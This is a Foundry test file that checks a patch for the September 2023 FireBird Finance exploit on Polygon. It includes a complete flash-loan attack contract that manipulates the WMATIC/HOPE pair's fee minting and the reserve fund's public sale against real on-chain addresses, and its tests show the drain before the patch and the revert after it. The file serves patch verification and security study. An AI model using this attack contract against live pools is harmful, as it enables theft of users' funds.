// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the FireBird Finance (Sep 2023, Polygon) WMATIC/HOPE pair.
//
// The fix (patch/fix.diff) has two parts:
//  1. FireBirdPair.swap() runs _mintFee() before it moves the reserves, so the protocol
//     fee counters (collectedFee0/1) are always turned into LP at the reserves the
//     fee-paying swap left behind. In the original code the counters wait until the next
//     mint()/burn(), and an attacker first skews the reserves with a large swap so that
//     _mintFee() prices the stale counter against a near-empty reserve.
//  2. FirebirdReserveFund.sellTokensToUsdc(), which market-sells with amountOutMin = 1,
//     is for the strategist only (like the fund's other selling functions), so nobody can
//     trigger the sale inside a transaction that has just skewed the WMATIC/USDC pool.
//
// The patched runtimes in patch/runtime/<address>.hex are the patched sources (patch/src/...)
// compiled with the on-chain contracts' exact compiler settings; they are built by
// crypto-training's scripts/build-poc-patch.mjs and are the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-09-FireBirdPair_exp --match-path test/FireBirdPair_patch.sol -vv

interface IFBRouter {
    function swapExactTokensForTokens(
        address tokenIn,
        address tokenOut,
        uint256 amountIn,
        uint256 amountOutMin,
        address[] memory path,
        uint8[] memory dexIds,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

interface IFBReserveFund {
    function collectFeeFromProtocol() external;
    function sellTokensToUsdc() external;
}

interface IFBPair {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function getCollectedFees() external view returns (uint112 collectedFee0, uint112 collectedFee1);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function factory() external view returns (address);
}

interface IFBFactory {
    function feeTo() external view returns (address);
}

interface IFBStrategist {
    function strategist() external view returns (address);
}

address constant BALANCER = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
address constant WMATIC_ADDR = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;
address constant USDC_ADDR = 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;
address constant HOPE_ADDR = 0xd78C475133731CD54daDCb430F7aAE4F03C1E660;
address constant ROUTER = 0xb31D1B1eA48cE4Bf10ed697d44B747287E785Ad4;
address constant RESERVE_FUND = 0x5D53C9F5017198333C625840306D7544516618e4;
address constant FLP_ADDR = 0x5E9cd0861F927ADEccfEB2C0124879b277Dd66aC;
address constant CE2C = 0xCe2cB67b11ec0399E39AF20433927424f9033233;

/// The DeFiHackLabs attack from test/FireBirdPair_exp.sol (same amounts, same calls),
/// moved into its own contract so it can run against both versions of the pair.
contract FireBirdAttacker {
    uint256 constant AMOUNT = 286_000_000_000_000_000_000_000;

    function run() external {
        IERC20(WMATIC_ADDR).approve(ROUTER, type(uint256).max);
        IERC20(USDC_ADDR).approve(ROUTER, type(uint256).max);
        IERC20(HOPE_ADDR).approve(ROUTER, type(uint256).max);

        address[] memory tokens = new address[](1);
        tokens[0] = WMATIC_ADDR;
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = AMOUNT;
        IBalancerVault(BALANCER).flashLoan(address(this), tokens, amounts, "");
        IERC20(WMATIC_ADDR).transfer(msg.sender, IERC20(WMATIC_ADDR).balanceOf(address(this)));
    }

    function receiveFlashLoan(address[] memory, uint256[] memory, uint256[] memory, bytes memory) external {
        require(msg.sender == BALANCER, "not balancer");
        for (uint256 i = 0; i < 3; i++) {
            _round();
        }
        IERC20(WMATIC_ADDR).transfer(BALANCER, AMOUNT);
    }

    function _round() internal {
        uint256 amountIn = 226_000_000_000_000_000_000_000;
        uint256 secAmount = _swap(WMATIC_ADDR, USDC_ADDR, AMOUNT - amountIn, CE2C);
        for (uint256 i = 0; i < 3; i++) {
            amountIn = _swap(WMATIC_ADDR, HOPE_ADDR, amountIn, FLP_ADDR);
            IFBReserveFund(RESERVE_FUND).collectFeeFromProtocol();
            amountIn = _swap(HOPE_ADDR, WMATIC_ADDR, amountIn, FLP_ADDR);
        }
        IFBReserveFund(RESERVE_FUND).sellTokensToUsdc();
        _swap(USDC_ADDR, WMATIC_ADDR, secAmount, CE2C);
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn, address pair) internal returns (uint256) {
        address[] memory path = new address[](1);
        path[0] = pair;
        uint8[] memory dexIds = new uint8[](1);
        dexIds[0] = 1;
        uint256[] memory results = IFBRouter(ROUTER).swapExactTokensForTokens(
            tokenIn, tokenOut, amountIn, 1, path, dexIds, address(this), type(uint256).max
        );
        return results[1];
    }
}

contract FireBirdPairPatchTest is Test {
    string constant PATCHED_PAIR = "patch/runtime/0x5e9cd0861f927adeccfeb2c0124879b277dd66ac.hex";
    string constant PATCHED_FUND = "patch/runtime/0xd01224268a0f2ff5659a14af96051701070a1211.hex";
    address constant FUND_IMPL = 0xd01224268A0f2FF5659A14AF96051701070a1211; // ReserveFund logic behind the proxy
    IFBPair constant FLP = IFBPair(FLP_ADDR);
    IERC20 constant WMATIC = IERC20(WMATIC_ADDR);
    IERC20 constant HOPE = IERC20(HOPE_ADDR);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8549", 48_149_138 - 1);
        vm.label(FLP_ADDR, "FLP");
        vm.label(RESERVE_FUND, "ReserveFund");
        vm.label(CE2C, "ce2c_FBP");
    }

    function _applyPatch() internal {
        vm.etch(FLP_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_PAIR))));
        vm.etch(FUND_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_FUND))));
    }

    function _deployAttacker() internal returns (FireBirdAttacker) {
        return new FireBirdAttacker{salt: bytes32(uint256(0xf1b))}();
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn) internal returns (uint256) {
        IERC20(tokenIn).approve(ROUTER, amountIn);
        address[] memory path = new address[](1);
        path[0] = FLP_ADDR;
        uint8[] memory dexIds = new uint8[](1);
        dexIds[0] = 1;
        return IFBRouter(ROUTER).swapExactTokensForTokens(
            tokenIn, tokenOut, amountIn, 1, path, dexIds, address(this), type(uint256).max
        )[1];
    }

    /// Control: on the original code the attack nets ~3,197.67 WMATIC and drains FLP.
    function test_vulnerable_exploitProfits() public {
        (uint112 r0Before, uint112 r1Before,) = FLP.getReserves();
        FireBirdAttacker attacker = _deployAttacker();
        attacker.run();
        (uint112 r0After, uint112 r1After,) = FLP.getReserves();
        uint256 profit = WMATIC.balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable: attacker profit (WMATIC)", profit, 18);
        emit log_named_decimal_uint("vulnerable: FLP WMATIC reserve lost", r0Before - r0After, 18);
        emit log_named_decimal_uint("vulnerable: FLP HOPE reserve lost", r1Before - r1After, 18);
        assertEq(profit, 3197670133537860835704, "the original code is exploitable");
    }

    /// The same attack on the patched code reverts; FLP, the ReserveFund and the attacker are unchanged.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint112 r0Before, uint112 r1Before,) = FLP.getReserves();
        uint256 fundWmaticBefore = WMATIC.balanceOf(RESERVE_FUND);
        FireBirdAttacker attacker = _deployAttacker();
        vm.expectRevert(bytes("!strategist"));
        attacker.run();
        (uint112 r0After, uint112 r1After,) = FLP.getReserves();
        emit log_named_decimal_uint("patched: attacker profit (WMATIC)", WMATIC.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("patched: FLP WMATIC reserve", r0After, 18);
        emit log_named_decimal_uint("patched: FLP HOPE reserve", r1After, 18);
        assertEq(WMATIC.balanceOf(address(this)), 0, "no profit");
        assertEq(WMATIC.balanceOf(address(attacker)), 0, "no profit");
        assertEq(r0After, r0Before, "FLP WMATIC reserve intact");
        assertEq(r1After, r1Before, "FLP HOPE reserve intact");
        assertEq(WMATIC.balanceOf(RESERVE_FUND), fundWmaticBefore, "ReserveFund not dumped");
    }

    /// The pair half of the fix on its own (ReserveFund left original): the same attack now
    /// runs to the end, but _mintFee() no longer turns the wash trades into oversized fee LP,
    /// so FLP keeps its reserves. What is left (~162 WMATIC) is the ReserveFund's own
    /// fee income, which the attacker still buys cheaply from its unprotected sale; the
    /// second change (sellTokensToUsdc() for the strategist only) closes that.
    function test_patched_pairAlone_feeMintNoLongerDrainsPool() public {
        vm.etch(FLP_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_PAIR))));
        (uint112 r0Before, uint112 r1Before,) = FLP.getReserves();
        FireBirdAttacker attacker = _deployAttacker();
        attacker.run();
        (uint112 r0After, uint112 r1After,) = FLP.getReserves();
        uint256 profit = WMATIC.balanceOf(address(this));
        emit log_named_decimal_uint("pair patched only: attacker profit (WMATIC)", profit, 18);
        emit log_named_decimal_uint("pair patched only: FLP WMATIC reserve lost", r0Before - r0After, 18);
        emit log_named_decimal_uint("pair patched only: FLP HOPE reserve lost", r1Before - r1After, 18);
        assertLt(profit, 200 ether, "profit cut from 3,197.67 WMATIC");
        assertLt(r0Before - r0After, 200 ether, "FLP no longer loses ~3,172 WMATIC");
        assertLt(r1Before - r1After, 20_000 ether, "FLP no longer loses ~59,614 HOPE");
    }

    /// Honest use still works: a swap gives exactly the same output, and the protocol fee
    /// still reaches feeTo as LP.
    function test_patched_swapAndProtocolFeeStillWork() public {
        address feeTo = IFBFactory(FLP.factory()).feeTo();
        deal(WMATIC_ADDR, address(this), 1_000 ether);
        uint256 snap = vm.snapshotState();
        uint256 outVuln = _swap(WMATIC_ADDR, HOPE_ADDR, 1_000 ether);
        vm.revertToState(snap);
        _applyPatch();
        uint256 lpBefore = FLP.balanceOf(feeTo);
        uint256 outPatched = _swap(WMATIC_ADDR, HOPE_ADDR, 1_000 ether);
        assertEq(outPatched, outVuln, "same swap output");
        (uint112 fee0, uint112 fee1) = FLP.getCollectedFees();
        assertEq(fee0, 1_000 ether * 20, "this swap's fee is pending");
        assertEq(fee1, 0, "older fees were already converted");
        // the next swap converts this swap's 2 WMATIC fee into LP for feeTo (lpMinted also
        // includes the fees already pending at the fork block, converted by the first swap)
        deal(HOPE_ADDR, address(this), 1_000 ether);
        _swap(HOPE_ADDR, WMATIC_ADDR, 1_000 ether);
        uint256 lpMinted = FLP.balanceOf(feeTo) - lpBefore;
        emit log_named_uint("patched: swap output (HOPE wei)", outPatched);
        emit log_named_decimal_uint("patched: fee LP minted to feeTo", lpMinted, 18);
        assertGt(lpMinted, 0, "protocol fee still minted");
    }

    /// The ReserveFund still sells for its strategist; only public callers are refused.
    function test_patched_strategistCanStillSell() public {
        _applyPatch();
        vm.expectRevert(bytes("!strategist"));
        IFBReserveFund(RESERVE_FUND).sellTokensToUsdc();
        address strategist = IFBStrategist(RESERVE_FUND).strategist();
        uint256 usdcBefore = IERC20(USDC_ADDR).balanceOf(RESERVE_FUND);
        vm.prank(strategist);
        IFBReserveFund(RESERVE_FUND).sellTokensToUsdc();
        emit log_named_decimal_uint("patched: USDC from strategist sale", IERC20(USDC_ADDR).balanceOf(RESERVE_FUND) - usdcBefore, 6);
        assertGt(IERC20(USDC_ADDR).balanceOf(RESERVE_FUND), usdcBefore, "strategist sale went through");
    }
}
